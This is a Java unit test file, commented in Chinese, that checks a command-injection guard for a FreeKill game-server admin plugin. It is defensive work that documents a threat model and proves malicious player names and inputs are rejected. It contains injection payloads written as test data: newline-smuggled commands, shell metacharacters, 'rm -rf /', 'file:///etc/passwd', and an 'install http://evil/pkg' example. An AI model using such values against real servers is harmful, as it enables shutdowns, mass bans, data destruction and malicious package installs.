package com.gameplatform.plugin.freekill.util;

import org.junit.jupiter.api.DisplayName;
import org.junit.jupiter.api.Test;
import org.junit.jupiter.params.ParameterizedTest;
import org.junit.jupiter.params.provider.ValueSource;

import static org.assertj.core.api.Assertions.assertThat;
import static org.assertj.core.api.Assertions.assertThatThrownBy;
import static org.assertj.core.api.Assertions.assertThatCode;

/**
 * 命令注入防护单元测试（本插件最高优先级安全项）
 *
 * <h3>威胁模型（为什么这不是"过度防御"）</h3>
 * FreeKill 的玩家名由<b>玩家自己注册</b>，服务端 {@code src/server/admin/shell.cpp}
 * 把 {@code kick}/{@code ban}/{@code msg} 的参数<b>原样拼进命令</b>，没有任何转义。
 * 所以只要管理员面板把一个含换行的名字送进 stdin，就是任意控制台命令执行：
 * <pre>
 * 注册名 = "x\nquit"        → 服务器直接关服
 * 注册名 = "x\nban 对方ID"  → 批量封号
 * 注册名 = "x\ninstall http://evil/pkg" → 装恶意拓展包
 * </pre>
 * 这里逐条证明：含换行的名字<b>在到达 stdin 之前</b>就被拒了。
 */
@DisplayName("命令注入防护")
class FkCommandGuardTest {

    // ==================== 1. 换行注入（最高危） ====================

    @Test
    @DisplayName("玩家名含 \\n 被拒绝（可注入 quit 关服）")
    void rejectsPlayerNameWithLineFeed() {
        assertThatThrownBy(() -> FkCommandGuard.requireIdentifier("黑客\nquit", "玩家名"))
                .isInstanceOf(IllegalArgumentException.class)
                .hasMessageContaining("换行");
        assertThatThrownBy(() -> FkCommandGuard.requireIdentifier("x\nquit", "玩家名"))
                .isInstanceOf(IllegalArgumentException.class);
    }

    @Test
    @DisplayName("玩家名含 \\r 被拒绝（CRLF 同样能造出新行）")
    void rejectsPlayerNameWithCarriageReturn() {
        assertThatThrownBy(() -> FkCommandGuard.requireIdentifier("x\rquit", "玩家名"))
                .isInstanceOf(IllegalArgumentException.class)
                .hasMessageContaining("换行");
        assertThatThrownBy(() -> FkCommandGuard.requireIdentifier("x\r\nquit", "玩家名"))
                .isInstanceOf(IllegalArgumentException.class);
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "x\nquit",
            "x\rquit",
            "x\r\nquit",
            "x\u0000quit",
            "x\u0007quit",
            "x\u001B[31mquit",
            "x\u2028quit",
            "x\u0085quit"
    })
    @DisplayName("各种控制字符/行分隔符都不能进玩家名")
    void rejectsControlCharactersInIdentifier(String evil) {
        assertThatThrownBy(() -> FkCommandGuard.requireIdentifier(evil, "玩家名"))
                .isInstanceOf(IllegalArgumentException.class);
        assertThat(FkCommandGuard.isIdentifier(evil)).isFalse();
    }

    // ==================== 2. shell 元字符 ====================

    @ParameterizedTest
    @ValueSource(strings = {
            "a;quit",
            "a|quit",
            "a&&quit",
            "a`quit`",
            "a$(quit)",
            "a'quit",
            "a\"quit",
            "a b",
            "a\tquit",
            "a\\quit",
            "a>quit",
            "a<quit",
            "a#quit",
            "a/quit",
            "a&",
            "a*b"
    })
    @DisplayName("shell 元字符与空白不能进标识符（白名单之外一律拒）")
    void rejectsShellMetacharacters(String evil) {
        assertThatThrownBy(() -> FkCommandGuard.requireIdentifier(evil, "玩家名"))
                .isInstanceOf(IllegalArgumentException.class);
    }

    // ==================== 3. 合法名字必须放行（避免防护过度） ====================

    @ParameterizedTest
    @ValueSource(strings = {"玩家甲", "player1", "Player_One", "a-b", "123", "a", "欧阳锋", "Sam_2-3"})
    @DisplayName("白名单内的名字正常放行（字母数字下划线汉字连字符）")
    void acceptsLegalIdentifiers(String legal) {
        assertThat(FkCommandGuard.requireIdentifier(legal, "玩家名")).isEqualTo(legal);
        assertThat(FkCommandGuard.isIdentifier(legal)).isTrue();
    }

    @Test
    @DisplayName("长度上限 32：33 个字符被拒，32 个通过")
    void enforcesLengthLimit() {
        String ok = "a".repeat(32);
        String tooLong = "a".repeat(33);
        assertThat(FkCommandGuard.requireIdentifier(ok, "玩家名")).isEqualTo(ok);
        assertThatThrownBy(() -> FkCommandGuard.requireIdentifier(tooLong, "玩家名"))
                .isInstanceOf(IllegalArgumentException.class)
                .hasMessageContaining("长度");
    }

    @Test
    @DisplayName("空名与纯空白被拒绝")
    void rejectsEmpty() {
        assertThatThrownBy(() -> FkCommandGuard.requireIdentifier(null, "玩家名"))
                .isInstanceOf(IllegalArgumentException.class);
        assertThatThrownBy(() -> FkCommandGuard.requireIdentifier("", "玩家名"))
                .isInstanceOf(IllegalArgumentException.class);
        assertThatThrownBy(() -> FkCommandGuard.requireIdentifier("   ", "玩家名"))
                .isInstanceOf(IllegalArgumentException.class);
        assertThat(FkCommandGuard.isIdentifier("")).isFalse();
    }

    @Test
    @DisplayName("首尾空白被 trim 后校验（前端常见）")
    void trimsBeforeValidating() {
        assertThat(FkCommandGuard.requireIdentifier("  玩家甲  ", "玩家名")).isEqualTo("玩家甲");
    }

    // ==================== 4. 广播文本：剔除换行而不是拒绝 ====================

    @Test
    @DisplayName("广播文本里的换行被剔除，不能造出新命令")
    void broadcastStripsNewlines() {
        String cleaned = FkCommandGuard.requireBroadcastText("公告：\nquit\n");
        assertThat(cleaned).doesNotContain("\n").doesNotContain("\r");
        assertThat(cleaned).isEqualTo("公告： quit");
    }

    @Test
    @DisplayName("广播文本含 CRLF + 控制字符被清洗")
    void broadcastSanitizesControlChars() {
        String cleaned = FkCommandGuard.sanitizeBroadcastText("hi\r\nthere\u0007!");
        assertThat(cleaned).isEqualTo("hi there!");
    }

    @Test
    @DisplayName("连续换行压缩成单个空格，不会留一堆空行")
    void broadcastCollapsesWhitespace() {
        assertThat(FkCommandGuard.sanitizeBroadcastText("a\n\n\n\nb")).isEqualTo("a b");
    }

    @Test
    @DisplayName("广播文本长度被截断到 200")
    void broadcastTruncates() {
        String cleaned = FkCommandGuard.requireBroadcastText("字".repeat(500));
        assertThat(cleaned).hasSize(FkCommandGuard.BROADCAST_MAX_LENGTH);
    }

    @Test
    @DisplayName("清洗后为空的广播被拒")
    void broadcastRejectsEmptyAfterCleaning() {
        assertThatThrownBy(() -> FkCommandGuard.requireBroadcastText("\n\r\n   \n"))
                .isInstanceOf(IllegalArgumentException.class);
    }

    // ==================== 5. 控制台自由输入 ====================

    @Test
    @DisplayName("控制台命令含换行被拒（一次 exec 只能下发一条）")
    void consoleCommandRejectsNewline() {
        assertThatThrownBy(() -> FkCommandGuard.requireSingleLineCommand("lsplayer\nquit"))
                .isInstanceOf(IllegalArgumentException.class)
                .hasMessageContaining("换行");
    }

    @ParameterizedTest
    @ValueSource(strings = {"lsplayer", "lsroom", "kick 玩家甲", "ban 玩家甲", "msg 服务器将在 5 分钟后重启",
            "upgrade freekill-core", "install https://gitee.com/Qsgs-Fans/freekill-core", "stat", "pkgs", "help"})
    @DisplayName("白名单动词被允许")
    void allowsWhitelistedVerbs(String command) {
        assertThat(FkCommandGuard.isAllowedConsoleCommand(command)).isTrue();
    }

    @ParameterizedTest
    @ValueSource(strings = {"quit", "crash", "kill", "reboot", "exit", "shutdown", "tempmute 1 x 12h", "unknowncmd"})
    @DisplayName("quit / crash 等危险动词不在白名单（关服走平台实例生命周期）")
    void rejectsDangerousVerbs(String command) {
        assertThat(FkCommandGuard.isAllowedConsoleCommand(command)).isFalse();
        assertThat(FkCommandGuard.isAllowedVerb(command.split(" ")[0])).isFalse();
    }

    @Test
    @DisplayName("动词大小写不敏感")
    void verbCheckIsCaseInsensitive() {
        assertThat(FkCommandGuard.isAllowedConsoleCommand("LsPlayer")).isTrue();
        assertThat(FkCommandGuard.isAllowedConsoleCommand("QUIT")).isFalse();
    }

    // ==================== 6. git URL ====================

    @ParameterizedTest
    @ValueSource(strings = {
            "https://gitee.com/Qsgs-Fans/freekill-core",
            "http://gitee.com/x/y.git",
            "git://example.com/repo"
    })
    @DisplayName("合法 git URL 通过")
    void acceptsGitUrls(String url) {
        assertThat(FkCommandGuard.requireGitUrl(url)).isEqualTo(url);
    }

    @ParameterizedTest
    @ValueSource(strings = {
            "https://gitee.com/a/b\nquit",
            "https://gitee.com/a/b ; quit",
            "https://gitee.com/a/b && rm -rf /",
            "file:///etc/passwd",
            "javascript:alert(1)",
            "https://gitee.com/a b",
            "https://gitee.com/`id`",
            ""
    })
    @DisplayName("注入型/非法协议 git URL 被拒")
    void rejectsBadGitUrls(String url) {
        assertThatThrownBy(() -> FkCommandGuard.requireGitUrl(url))
                .isInstanceOf(IllegalArgumentException.class);
    }

    // ==================== 7. 时长与端口 ====================

    @ParameterizedTest
    @ValueSource(strings = {"30m", "12h", "7d", "1mo", "60MO"})
    @DisplayName("合法封禁时长通过")
    void acceptsBanDurations(String duration) {
        assertThatCode(() -> FkCommandGuard.requireBanDuration(duration)).doesNotThrowAnyException();
    }

    @ParameterizedTest
    @ValueSource(strings = {"30", "0m", "30x", "30m;quit", "-1h", "12h\nquit", ""})
    @DisplayName("非法封禁时长被拒")
    void rejectsBadBanDurations(String duration) {
        assertThatThrownBy(() -> FkCommandGuard.requireBanDuration(duration))
                .isInstanceOf(IllegalArgumentException.class);
    }

    @Test
    @DisplayName("端口 1024–65535 通过，否则拒绝（R9：服务端对非法端口静默随机）")
    void validatesPort() {
        assertThat(FkCommandGuard.requirePort(1024)).isEqualTo(1024);
        assertThat(FkCommandGuard.requirePort(65535)).isEqualTo(65535);
        assertThat(FkCommandGuard.requirePort(9527)).isEqualTo(9527);
        assertThatThrownBy(() -> FkCommandGuard.requirePort(1023))
                .isInstanceOf(IllegalArgumentException.class);
        assertThatThrownBy(() -> FkCommandGuard.requirePort(65536))
                .isInstanceOf(IllegalArgumentException.class);
        assertThatThrownBy(() -> FkCommandGuard.requirePort(0))
                .isInstanceOf(IllegalArgumentException.class);
    }

    // ==================== 8. 端到端：注入名无法拼进命令 ====================

    @Test
    @DisplayName("端到端：即使绕过前端，拼接出的命令里也不会出现第二个命令")
    void endToEndNoSecondCommandCanBeBuilt() {
        String evilName = "黑客\nquit";
        // 模拟服务层的拼接方式：先白名单校验，再拼命令
        assertThatThrownBy(() -> {
            String safe = FkCommandGuard.requireIdentifier(evilName, "玩家名");
            // 这一行永远到不了
            String command = "kick " + safe;
            assertThat(command).doesNotContain("\n");
        }).isInstanceOf(IllegalArgumentException.class);

        // 反向证明：如果绕过白名单直接拼，命令里确实有换行 —— 所以白名单是唯一防线
        String naive = "kick " + evilName;
        assertThat(naive).contains("\nquit");
    }
}
